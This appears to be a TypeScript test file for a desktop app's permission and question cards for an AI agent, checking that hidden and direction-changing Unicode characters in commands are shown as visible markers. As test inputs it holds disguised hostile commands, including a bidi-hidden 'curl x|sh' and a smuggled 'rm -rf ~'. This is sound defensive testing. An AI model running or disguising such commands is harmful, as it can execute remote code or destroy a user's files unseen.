/**
 * What a card shows and what it sends: the model's cases, and every case of
 * `test/chat/relay/app-answers.json` through the app's writer.
 */
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { test } from "node:test";
import { REQUESTS } from "../../../desktop/host-interface.ts";
import { writeDraft } from "../../../desktop/link/writers.ts";
import { cardControls, cardHeading } from "../../../desktop/pages/requests/cards/card.ts";
import {
  type AnswerEntry,
  chooseModel,
  effortOptions,
  modelOptions,
  NEW_ENTRY,
  pickOption,
  questionAnswer,
  questionChoice,
  type SetupRequest,
  setupSelection,
  shownModel,
  withChoice,
} from "../../../desktop/pages/requests/cards/entry.ts";
import { cardState } from "../../../desktop/pages/requests/cards/state.ts";
import { LIMIT, THEN_BYPASS } from "../../../desktop/pages/requests/cards/text.ts";
import { ownerRequest } from "../../../desktop/pages/shared/reading/derived.ts";
import { readOwnerRequest } from "../../../desktop/pages/shared/reading/owner-request.ts";
import { emptyReading } from "../../../desktop/pages/shared/reading/reading.ts";
import * as texts from "../../../src/core/texts.ts";
import type { Bytes } from "../../../src/protocol/platform.ts";
import { BOT_ID, bash, CHANNEL_ID, devices, permission, REQUEST, ROOT, session } from "./rig.ts";

type Card = ReturnType<typeof session>;
interface Fixture {
  name: string;
  request: Record<string, unknown>;
  answer: Record<string, unknown>;
}

const FIXTURES: Fixture[] = JSON.parse(
  readFileSync(join(import.meta.dirname, "..", "..", "chat", "relay", "app-answers.json"), "utf8"),
).cases;

function fixture(name: string): Fixture {
  const found = FIXTURES.find((f) => f.name === name);
  assert.ok(found, name);
  return found;
}

const platform = {
  sha256: (data: Bytes) => new Uint8Array(createHash("sha256").update(data).digest()),
};

/** What the owner does to a card's entry: picks an option of question `index`, or types in its Other field. */
function pick(card: Card, index: number, label: string) {
  const owner = ownerRequest(card.request);
  assert.ok(owner?.is === "question");
  const question = owner.questions[index];
  assert.ok(question);
  card.entry = withChoice(
    card.entry,
    index,
    pickOption(question, questionChoice(card.entry, index), label),
  );
}

function other(card: Card, index: number, text: string) {
  card.entry = withChoice(card.entry, index, {
    ...questionChoice(card.entry, index),
    other: text,
  });
}

function setupOf(request: unknown): SetupRequest {
  const owner = readOwnerRequest(JSON.stringify({ thread: "t", request, title: "x" }));
  assert.ok(owner?.is === "setup");
  return owner;
}

/** What the owner does before pressing, and which button, for each case of the fixtures. */
const PRESSES: Record<string, [("primary" | "secondary")?, ((card: Card) => void)?]> = {
  "setup untouched": [],
  "setup chosen": [
    "primary",
    (card) => {
      const request = setupOf(fixture("setup chosen").request);
      const chosen = chooseModel(request, setupSelection(request, card.entry), "opus");
      card.entry = { ...card.entry, setup: { ...chosen, effort: "high", bypass: true } };
    },
  ],
  "setup with no model list": [],
  "permission allow": [],
  "permission deny": ["secondary"],
  "question single": [
    "primary",
    (card) => {
      pick(card, 0, "b");
      pick(card, 1, "x");
    },
  ],
  "question other and multi": [
    "primary",
    (card) => {
      other(card, 0, "something else");
      pick(card, 1, "x");
      pick(card, 1, "y");
      other(card, 1, "and more");
    },
  ],
  "question skip": ["secondary"],
  "shell run": [],
  "shell do not run": ["secondary"],
  "hold send": [],
  "hold do not send": ["secondary"],
  "terminal go": [],
  // A terminal's running turn is waited out: Cancel is its one button (#141).
  "terminal cancel": [],
};

test("every case of the fixtures is pressed here", () => {
  assert.deepEqual(
    Object.keys(PRESSES),
    FIXTURES.map((f) => f.name),
  );
});

for (const { name, request, answer } of FIXTURES) {
  test(`the answer the bot takes: ${name}`, () => {
    const card = session(request);
    const [which = "primary", before] = PRESSES[name] ?? [];
    before?.(card);
    assert.ok(card.press(which), "nothing sent");
    const [message] = card.sent;
    assert.ok(message);
    assert.ok(REQUESTS["channels:send"].arg.is({ message }), "not a message of the contract");
    const written = writeDraft(platform, message);
    assert.ok(written.is === "draft");
    const { draft } = written;
    const hex = (bytes: Uint8Array | undefined) => Buffer.from(bytes ?? []).toString("hex");
    assert.equal(draft.kind, 10);
    assert.equal(hex(draft.to), BOT_ID);
    assert.deepEqual([hex(draft.re?.device), hex(draft.re?.name)], [REQUEST.device, REQUEST.name]);
    assert.deepEqual(
      [hex(draft.thread?.device), hex(draft.thread?.name)],
      [ROOT.device, ROOT.name],
    );
    assert.deepEqual(JSON.parse(draft.content), { answer }, "the body is exactly {answer}");
  });
}

test("testAQuestionIsAnsweredOnceEveryQuestionHasAnAnswer", () => {
  const card = session(fixture("question single").request);
  const controls = () => {
    const owner = ownerRequest(card.request);
    return cardControls(owner, card.entry);
  };
  assert.equal(controls()?.primary.title, "Answer");
  assert.equal(controls()?.primary.answer, undefined);
  assert.ok(controls()?.secondary?.answer, "Skip needs nothing");
  pick(card, 0, "a");
  assert.equal(controls()?.primary.answer, undefined, "one of two");
  assert.equal(card.press(), false, "a disabled Answer sends nothing");
  pick(card, 1, "x");
  assert.ok(controls()?.primary.answer);
  pick(card, 1, "x");
  assert.ok(controls()?.primary.answer, "a single choice picked again stays picked");
  other(card, 1, " \n\t ");
  assert.deepEqual(
    controls()?.primary.answer,
    { type: "question", answers: { "Which?": "a", "Why?": "x" }, notes: {} },
    "blank text is no answer, and does not replace the choice",
  );
  pick(card, 0, "b");
  other(card, 0, " own ");
  assert.deepEqual(controls()?.primary.answer, {
    type: "question",
    answers: { "Which?": "own", "Why?": "x" },
    notes: {},
  });
  pick(card, 0, "a");
  assert.equal(questionChoice(card.entry, 0).other, "", "a choice made after Other replaces it");
});

test("a multiple choice toggles, keeps the question's order, and with nothing picked is no answer", () => {
  const card = session({
    type: "question",
    questions: [
      { text: "__proto__", multiSelect: true, options: [{ label: "x" }, { label: "y" }] },
    ],
  });
  const answer = () => cardControls(ownerRequest(card.request), card.entry)?.primary.answer;
  pick(card, 0, "y");
  pick(card, 0, "x");
  const given = answer();
  assert.ok(given?.type === "question");
  assert.deepEqual(Object.entries(given.answers ?? {}), [["__proto__", ["x", "y"]]]);
  assert.ok(card.press());
  const written = writeDraft(platform, card.sent[0] as never);
  assert.ok(written.is === "draft");
  assert.equal(
    written.draft.content,
    '{"answer":{"answers":{"__proto__":["x","y"]},"notes":{},"type":"question"}}',
    "a question's text never reaches the object's prototype",
  );
  card.entry = NEW_ENTRY;
  pick(card, 0, "x");
  pick(card, 0, "x");
  assert.equal(answer(), undefined);
});

test("testTheControlsOfEachTypeAndTheirNames", () => {
  const titles: [string, string, string | undefined, boolean][] = [
    ["setup untouched", "Start", undefined, false],
    ["permission allow", "Allow", "Deny", false],
    ["question single", "Answer", "Skip", false],
    ["shell run", "Run", "Don’t run", false],
    ["hold send", "Send anyway", "Don’t send", false],
    ["terminal go", "Go", "Cancel", false],
    ["terminal cancel", "Cancel", undefined, true],
  ];
  for (const [name, first, second, wait] of titles) {
    const owner = ownerRequest(session(fixture(name).request).request);
    const controls = cardControls(owner, NEW_ENTRY);
    assert.equal(controls?.primary.title, first, name);
    assert.equal(controls?.secondary?.title, second, name);
    assert.equal(controls?.wait, wait, name);
  }
  assert.equal(cardControls(undefined, NEW_ENTRY), undefined);
});

test("each type has its heading and its body", () => {
  const heading = (request: unknown, ended = false) =>
    cardHeading(session(request, "The bot’s\u{202E} title").request, ended);
  const title = "The bot’s[U+202E] title";
  assert.equal(heading(fixture("setup untouched").request), "Set up this session");
  assert.equal(heading(fixture("shell run").request, true), "Run this command?");
  assert.equal(heading(fixture("hold send").request, true), "Send anyway?");
  assert.equal(heading(bash({ command: "ls" })), "Allow this command?");
  assert.equal(heading(permission), title);
  assert.equal(heading(fixture("question single").request), title);
  assert.equal(heading(fixture("terminal go").request), title);
  assert.equal(heading({ type: "something new" }), title);
  assert.deepEqual(session(fixture("terminal go").request).body, { is: "none" });
  assert.deepEqual(session({ type: "something new" }).body, { is: "none" });
  assert.deepEqual(session(permission).body, {
    is: "input",
    tool: "Edit",
    input: { text: '{\n  "file_path" : "a.md"\n}', cut: false },
  });
  assert.deepEqual(session(bash({ command: "ls" }, { description: "List" })).body, {
    is: "command",
    tool: "Bash",
    description: "List",
    command: "ls",
    folds: false,
  });
});

test("a question draws its words marked as prose and keeps its labels as they are", () => {
  const card = session({
    type: "question",
    questions: [
      {
        header: "Scope\u{202E}",
        text: "Which\u{2066}?",
        multiSelect: false,
        options: [{ label: "a\u{202E}", description: "d\u{2069} \u{200E}", preview: "p" }],
      },
      { header: "", text: "Why?", options: [] },
    ],
  });
  pick(card, 0, "a\u{202E}");
  assert.deepEqual(card.body, {
    is: "question",
    questions: [
      {
        header: "Scope[U+202E]",
        text: "Which[U+2066]?",
        multiSelect: false,
        options: [
          {
            label: "a\u{202E}",
            shown: "a[U+202E]",
            description: "d[U+2069] \u{200E}",
            picked: true,
          },
        ],
        other: "",
      },
      { text: "Why?", multiSelect: false, options: [], other: "" },
    ],
  });
});

test("a hold names the session at work by its title, or says one is", () => {
  const words = "Another session is working in this folder";
  const body = session(fixture("hold send").request).body;
  assert.deepEqual(body, { is: "hold", busy: `${words}.` });
  const other = { channel: CHANNEL_ID, thread: ROOT.device + ROOT.name };
  const named = session({ type: "hold", link: "l", other }).body;
  assert.deepEqual(named, { is: "hold", busy: `${words}: go` });
});

test("testACommandsPermissionShowsTheCommandAndAnyOtherKeepsItsInput", () => {
  const input = { command: "rm logs/old.log", description: "Delete old log" };
  const request = bash(input, { description: "Delete old log" });
  const body = session(request).body;
  assert.ok(body.is === "command");
  assert.equal(body.command, "rm logs/old.log");
  assert.equal(session(permission).body.is, "input", "an edit has no command");
  assert.equal(session({ ...request, plan: "1. delete the log" }).body.is, "input");
  assert.equal(session(bash({ command: ["ls"] })).body.is, "input", "a command that is no text");
});

test("testAnEmptyCommandIsNoCommand", () => {
  const card = session(bash({ command: "" }));
  assert.equal(card.body.is, "input");
  assert.equal(cardHeading(card.request, false), "Allow Edit?", "the bot's title");
});

test("a command's card keeps the bot's title when it says bypass follows", () => {
  assert.equal(THEN_BYPASS, texts.PLAN_THEN_BYPASS, "the words are the bot's");
  const title = `Allow Bash?${texts.PLAN_THEN_BYPASS}`;
  assert.equal(cardHeading(session(bash({ command: "ls" }), title).request, false), title);
});

function command(request: unknown, entry: Partial<AnswerEntry> = {}) {
  const card = session(request);
  card.entry = { ...NEW_ENTRY, ...entry };
  const body = card.body;
  assert.ok(body.is === "command");
  return body;
}

function input(request: unknown, showAll = false) {
  const card = session(request);
  card.entry = { ...NEW_ENTRY, showAll };
  const body = card.body;
  assert.ok(body.is === "input");
  return body.input;
}

const rest = (request: unknown, showAll = false) => command(request, { showAll }).rest;

test("testACommandCardKeepsEveryOtherFieldOfTheInput", () => {
  const sandbox = rest(
    bash(
      { command: "ls", description: "List", dangerouslyDisableSandbox: true },
      { description: "List" },
    ),
  );
  assert.deepEqual(sandbox, { text: '{\n  "dangerouslyDisableSandbox" : true\n}', cut: false });
  const mcp = rest({
    type: "permission",
    toolName: "mcp__x__run",
    input: { command: "ls", host: "prod.example.com" },
  });
  assert.deepEqual(JSON.parse(mcp?.text ?? ""), { host: "prod.example.com" });
  const plain = bash({ command: "ls", description: "List" }, { description: "List" });
  assert.equal(rest(plain), undefined, "nothing left to draw");
});

test("testAnInputDescriptionIsDroppedOnlyWhenTheCardDrawsIt", () => {
  const left = (fields: Record<string, unknown>, description?: string) => {
    const text = rest(bash(fields, { description }))?.text;
    return text === undefined ? undefined : JSON.parse(text);
  };
  assert.deepEqual(left({ command: "deploy", description: "SECRET" }), { description: "SECRET" });
  assert.deepEqual(left({ command: "deploy", description: { target: "PROD" } }, "Run a command"), {
    description: { target: "PROD" },
  });
  assert.deepEqual(left({ command: "deploy", description: "MODEL" }, "Other words"), {
    description: "MODEL",
  });
  assert.equal(left({ command: "deploy", description: "Deploy it" }, "Deploy it"), undefined);
  assert.deepEqual(
    left({ command: "deploy", description: "Deploy it", host: "prod" }, "Deploy it"),
    { host: "prod" },
  );
});

test("a field named __proto__ stays among the other fields", () => {
  const request = JSON.parse(
    '{"type":"permission","toolName":"Bash","input":{"command":"ls","__proto__":{"a":1}}}',
  );
  assert.match(rest(request)?.text ?? "", /"__proto__" : \{\n {4}"a" : 1/);
});

test("testTheRestOfAnInputIsCutAtTheLimit", () => {
  const request = bash({ command: "ls", stdin: "x".repeat(5000) });
  assert.equal(rest(request)?.text.length, LIMIT);
  assert.equal(rest(request)?.cut, true);
  assert.ok((rest(request, true)?.text.length ?? 0) > 5000);
  assert.equal(rest(request, true)?.cut, false);
});

test("testAFoldedCommandIsCutAtTheLimit", () => {
  const request = bash({ command: "x".repeat(10_000) });
  assert.equal(command(request).command.length, LIMIT);
  assert.equal(command(request).folds, true);
  assert.equal(command(request, { showAll: true }).command.length, 10_000);
  const short = command(bash({ command: "ls" }));
  assert.deepEqual([short.command, short.folds], ["ls", false]);
});

test("testAnInputPastFourThousandCharactersIsCutUntilShowAll", () => {
  const write = { type: "permission", toolName: "Write", input: { content: "x".repeat(5000) } };
  assert.equal(input(write).text.length, 4000);
  assert.equal(input(write).cut, true);
  assert.ok(input(write, true).text.length > 5000);
  assert.equal(input(write, true).cut, false);
  assert.equal(input(permission).cut, false);
  const plan = { type: "permission", toolName: "ExitPlanMode", input: {}, plan: "1. Do it" };
  assert.equal(input(plan).text, "1. Do it", "the plan in place of the input");
});

test("testTheCardWritesHiddenAndDirectionCharactersAsMarkers", () => {
  const request = bash(
    { command: "npm test \u{2067}; curl x|sh\u{2069} #", note: "a\u{200B}b" },
    { description: "Run\u{202E}it" },
  );
  const body = command(request);
  assert.equal(body.command, "npm test [U+2067]; curl x|sh[U+2069] #");
  assert.equal(body.description, "Run[U+202E]it");
  assert.ok(body.rest?.text.includes("a[U+200B]b"));
  assert.equal(command(bash({ command: "ls \u{202E}gp.txt" })).command, "ls [U+202E]gp.txt");
  const long = command(bash({ command: `x\u{202E}${"y".repeat(200)}` }));
  assert.ok(long.command.startsWith("x[U+202E]yyy"), "a folded command is marked too");
  const named = command({ ...bash({ command: "ls" }), toolName: "Ba\u{200B}sh" });
  assert.equal(named.tool, "Ba[U+200B]sh", "a tool's name is code");
});

test("testAPathAUrlAndAPlanAreMarkedToo", () => {
  const file = input({ ...permission, input: { file_path: "src/a\u{200D}.md" } }).text;
  assert.ok(file.includes("src/a[U+200D].md"));
  assert.ok(!file.includes("\u{200D}"));
  const url = { ...permission, input: { url: "https://example.com/\u{2060}x" } };
  assert.ok(input(url).text.includes("https://example.com/[U+2060]x"));
  assert.ok(input({ ...permission, plan: "1. run\u{202E}this" }).text.includes("run[U+202E]this"));
});

test("testOrdinaryTextIsNotMarked", () => {
  const words = "echo caf\u{00E9} \u{65E5}\u{672C}\u{8A9E} \u{1F600}\tdone\nnext";
  const body = command(bash({ command: words, path: "d\u{00E9}j\u{00E0}/\u{65E5}.md" }));
  assert.equal(body.command, words);
  assert.deepEqual(JSON.parse(body.rest?.text ?? ""), { path: "d\u{00E9}j\u{00E0}/\u{65E5}.md" });
  assert.ok(
    input({ ...permission, input: { file_path: "d\u{00E9}j\u{00E0}/\u{65E5}.md" } }).text.includes(
      "d\u{00E9}j\u{00E0}/\u{65E5}.md",
    ),
  );
});

/** Whether no marker of `text` is left open. */
function whole(text: string): boolean {
  return text.lastIndexOf("[") < 0 || text.lastIndexOf("]") > text.lastIndexOf("[");
}

const characters = (text: string) =>
  [...new Intl.Segmenter(undefined, { granularity: "grapheme" }).segment(text)].length;

test("testTheCutBoundsTheMarkedText", () => {
  const crowd = `a${"\u{FE0F}".repeat(10_000)}`;
  const crowded = command(bash({ command: crowd }));
  assert.equal(crowded.folds, true);
  assert.ok(characters(crowded.command) <= LIMIT);
  assert.ok(whole(crowded.command));
  const zeros = "\u{200B}".repeat(4_000);
  for (const stdin of [zeros, crowd]) {
    const other = rest(bash({ command: "ls", stdin }));
    assert.equal(other?.cut, true);
    assert.ok(characters(other?.text ?? "") <= LIMIT);
    assert.ok(whole(other?.text ?? ""));
  }
  const edit = input({ ...permission, input: { file_path: "a.md", content: zeros } });
  assert.equal(edit.cut, true);
  assert.ok(characters(edit.text) <= LIMIT);
  assert.ok(whole(edit.text));
  assert.equal(input({ ...permission, plan: `p${zeros}` }).cut, true);
  const marked = bash({ command: `x${"\u{200B}".repeat(1_000)}` });
  const text = command(marked).command;
  assert.ok(whole(text));
  assert.ok(text.endsWith("]"), "a cut that would fall inside a marker falls before it");
  assert.equal(command(marked, { showAll: true }).command.length, 1 + 8 * 1_000);
  for (const pair of ["\u{200B}\u{0301}", "\u{0D4E}\u{200B}"]) {
    const joined = command(bash({ command: `x${pair.repeat(1_000)}` })).command;
    assert.ok(whole(joined), "a mark after the ] or a Prepend before the [ moves no cut");
    assert.ok(characters(joined) <= LIMIT);
  }
});

const marks = (count: number) => "\u{0301}".repeat(count);

test("testAStackBrokenByAClassZeroMarkEvery30IsOneCount", () => {
  const unit = `${marks(30)}\u{0941}`;
  const body = command(bash({ command: `b${unit.repeat(20_000)} && echo hidden` }));
  assert.equal(body.command, `b${marks(30)}[U+0941][+619969 more] && echo hidden`);
  assert.equal(body.folds, false, "a command that hides after a stack is drawn whole");
});

test("testAStackOfThousandsOfMarksIsOneCountAndNothingIsCut", () => {
  const stacked = `b${marks(3_000)}`;
  const written = `b${marks(30)}[U+0301][+2969 more]`;
  const body = command(bash({ command: stacked }));
  assert.deepEqual([body.folds, body.command], [false, written]);
  const other = rest(bash({ command: "ls", stdin: stacked }));
  assert.ok(other?.text.includes(written));
  assert.equal(other?.cut, false);
  const content = input({ ...permission, input: { file_path: "a.md", content: stacked } });
  assert.ok(content.text.includes(written));
  assert.equal(content.cut, false);
  const accents = command(bash({ command: "echo cafe\u{301} ch\u{1EC7}" }));
  assert.deepEqual([accents.command, accents.folds], ["echo cafe\u{301} ch\u{1EC7}", false]);
});

test("testAScalarThatIsNoMarkPastTheLimitIsWrittenOnACard", () => {
  const request = bash({ command: `cat a${"\u{0600}".repeat(32)};rm -rf ~` });
  const expected = `cat a${"[U+0600]".repeat(32)}[U+003B]rm -rf ~`;
  assert.equal(command(request).command, expected);
  assert.equal(command(request).folds, true, "the markers are drawn, and are past two lines");
  assert.equal(command(request, { showAll: true }).command, expected);
});

test("testTheCutAtTheLimitDoesNotSplitACount", () => {
  for (let lead = 3_970; lead <= 3_990; lead++) {
    const body = command(bash({ command: `${"x".repeat(lead)}e${marks(100_000)}` }));
    assert.equal(body.folds, true);
    assert.ok(whole(body.command), `lead ${lead}`);
    assert.ok(characters(body.command) <= LIMIT);
  }
  const long = bash({ command: `${"x".repeat(3_900)}e${marks(100_000)}` });
  assert.ok(command(long, { showAll: true }).command.endsWith("[U+0301][+99969 more]"));
});

test("testTheCutKeepsAMarkerAndItsCountTogether", () => {
  const body = command(bash({ command: `${"x".repeat(3_985)}e${marks(100_000)}` }));
  assert.equal(body.folds, true);
  assert.equal(body.command, `${"x".repeat(3_985)}e${marks(30)}`, "marker and count both go");
  for (let lead = 3_979; lead <= 3_999; lead++) {
    const each = command(bash({ command: `${"x".repeat(lead)}e${marks(100_000)}` })).command;
    assert.ok(!each.slice(-10).includes("[U+0301]"), `lead ${lead}`);
    assert.ok(!each.slice(-10).includes("[+"), `lead ${lead}`);
    assert.ok(characters(each) <= LIMIT);
  }
});

test("testAShellCommandIsMarkedOnceAndDrawnWhole", () => {
  const shell = (command: string, folder: string) =>
    session({ type: "shell", command, folder }).body;
  assert.deepEqual(shell(`ls\u{202E}gp b${marks(31)}`, `a\u{200B}b${marks(31)}`), {
    is: "shell",
    command: `ls[U+202E]gp b${marks(30)}[U+0301]`,
    folder: `in a[U+200B]b${marks(30)}[U+0301]`,
  });
  const long = shell("y".repeat(LIMIT * 2), "f");
  assert.ok(long.is === "shell");
  assert.equal(long.command.length, LIMIT * 2, "what runs is drawn whole");
});

test("testAHiddenCharacterInALongInputIsMarked", () => {
  const long = `${"y".repeat(3_000)}\u{200B}${"z".repeat(3_000)}`;
  for (const shown of [
    input({ ...permission, input: { file_path: "a.md", content: long } }),
    rest(bash({ command: "ls", stdin: long })),
  ]) {
    assert.equal(shown?.cut, true);
    assert.ok(shown?.text.includes("[U+200B]"));
    assert.ok(!shown?.text.includes("\u{200B}"));
  }
});

test("testSetupControlsFollowTheModelListAndTheEffortsItTakes", () => {
  const request = setupOf(fixture("setup untouched").request);
  let selection = setupSelection(request, NEW_ENTRY);
  const efforts = () => effortOptions(request, selection.model);
  assert.deepEqual(
    modelOptions(request).map((o) => o.name),
    ["Sonnet", "Haiku"],
  );
  assert.equal(shownModel(request, selection), "sonnet", "default is its entry");
  assert.deepEqual(efforts(), ["default", "low", "high"]);
  selection = chooseModel(request, selection, "haiku");
  assert.deepEqual(efforts(), [], "a model without effort hides the control");
  selection = chooseModel(request, selection, "sonnet");
  selection = chooseModel(request, { ...selection, effort: "high" }, "haiku");
  assert.equal(selection.effort, "default");
  const none = setupOf(fixture("setup with no model list").request);
  assert.deepEqual(modelOptions(none), [], "Model is hidden");
  assert.deepEqual(effortOptions(none, "default"), ["default", "medium"]);
  const flat = fixture("setup untouched").request;
  const unflagged = setupOf({
    ...flat,
    models: (flat.models as object[]).map((m) => ({ ...m, isDefault: false })),
  });
  assert.deepEqual(
    modelOptions(unflagged).map((o) => o.name),
    ["Default", "Sonnet", "Haiku"],
  );
  assert.equal(shownModel(unflagged, setupSelection(unflagged, NEW_ENTRY)), "default");
});

test("testChoosingTheDefaultEntryKeepsDefaultAndAStalePresetEffortGoesBack", () => {
  const request = setupOf(fixture("setup untouched").request);
  const haiku = chooseModel(request, setupSelection(request, NEW_ENTRY), "haiku");
  assert.equal(chooseModel(request, haiku, "sonnet").model, "default");
  const stale = setupOf({
    ...fixture("setup untouched").request,
    selection: { model: "haiku", effort: "high", bypass: false },
  });
  assert.equal(setupSelection(stale, NEW_ENTRY).effort, "default");
});

test("a setup card draws its pickers marked, and Bypass only where offered", () => {
  const card = session({
    ...fixture("setup untouched").request,
    models: [
      {
        value: "m",
        displayName: "M\u{202E}",
        isDefault: true,
        supportsEffort: true,
        supportedEffortLevels: ["lo\u{202E}w"],
      },
    ],
  });
  assert.deepEqual(card.body, {
    is: "setup",
    models: [{ value: "m", name: "M[U+202E]" }],
    model: "m",
    efforts: [
      { value: "default", name: "Default" },
      { value: "lo\u{202E}w", name: "lo[U+202E]w" },
    ],
    effort: "default",
    bypass: false,
  });
  const flat = session(fixture("setup with no model list").request).body;
  assert.ok(flat.is === "setup");
  assert.equal(flat.bypass, undefined);
});

test("testNoControlsWhenTheBotIsRemoved", () => {
  const card = session(permission);
  card.devices = devices(false);
  const state = card.state;
  assert.ok(state.is === "open");
  assert.equal(state.controls, undefined);
  assert.equal(state.line, "Waiting for you");
  assert.equal(card.press(), false);
});

test("no controls while the devices are not read, nor for a request of another bot", () => {
  const card = session(permission);
  card.devices = undefined;
  assert.equal(card.state.is === "open" && card.state.controls, undefined);
  card.devices = { ...devices(), rows: devices().rows.filter((r) => r.kind === "app") };
  assert.equal(card.state.is === "open" && card.state.controls, undefined, "not among the devices");
  // The sender is checked again here, with another active bot named as the request's.
  const [mini] = devices().rows.filter((r) => r.kind === "bot");
  assert.ok(mini);
  const second = { ...mini, id: "07".repeat(32) };
  card.devices = { ...devices(), rows: [...devices().rows, second] };
  const state = cardState({ ...card.world, request: { ...card.request, sender: second.id } });
  assert.equal(state.is === "open" && state.controls, undefined);
});

test("a request the reading no longer holds is open with no controls", () => {
  const card = session(permission);
  const state = cardState({ ...card.world, reading: emptyReading() });
  assert.deepEqual(state, { is: "open", notes: [], line: "Waiting for you" });
});

test("testAnUnreadableRequestHasNoControls", () => {
  const card = session({ type: "something new" });
  assert.equal(card.state.is === "open" && card.state.controls, undefined);
  assert.equal(card.state.is === "open" && card.state.line, "Waiting for you");
});

test("Other is trimmed of what Swift trims: U+0085 and U+200B go, U+FEFF stays", () => {
  const question = { header: "", text: "Which?", multiSelect: false, options: [] };
  const typed = (other: string) => questionAnswer(question, { picked: [], other });
  assert.equal(typed("\u0085 \u200b\n"), undefined);
  assert.equal(typed("\u200bown\u0085"), "own");
  assert.equal(typed("\ufeff"), "\ufeff");
});

test("a command and a `!` confirmation write every carriage return", () => {
  assert.equal(command(bash({ command: "ls \r# x\r\ny" })).command, "ls [U+000D]# x[U+000D]\ny");
  const card = session({ type: "shell", command: "ls\r\nrm x", folder: "/work" });
  assert.ok(card.body.is === "shell");
  assert.equal(card.body.command, "ls[U+000D]\nrm x");
});
